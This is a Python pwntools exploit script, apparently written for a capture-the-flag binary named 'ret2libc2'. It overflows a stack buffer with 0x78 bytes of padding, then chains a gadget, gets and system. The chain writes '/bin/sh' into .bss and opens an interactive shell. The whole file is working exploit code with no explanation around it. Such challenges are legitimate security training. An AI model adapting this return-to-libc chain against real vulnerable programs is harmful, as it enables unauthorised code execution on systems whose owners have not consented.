from pwn import *

context(os="linux", arch="amd64") 
p = process('./ret2libc2')
elf = ELF('./ret2libc2')
libc = elf.libc
#gdb.attach(p)

sysaddr = 0x4010d0
getsaddr = 0x401110
gadget = 0x40123e
shaddr = 0x402004
retaddr = 0x401222
bssaddr = 0x404500
payload = b'a' * 0x78 + p64(gadget) + p64(bssaddr) + p64(getsaddr) + p64(gadget) + p64(bssaddr) + p64(sysaddr)

p.sendline(payload)
p.sendline(b'/bin/sh')
p.interactive()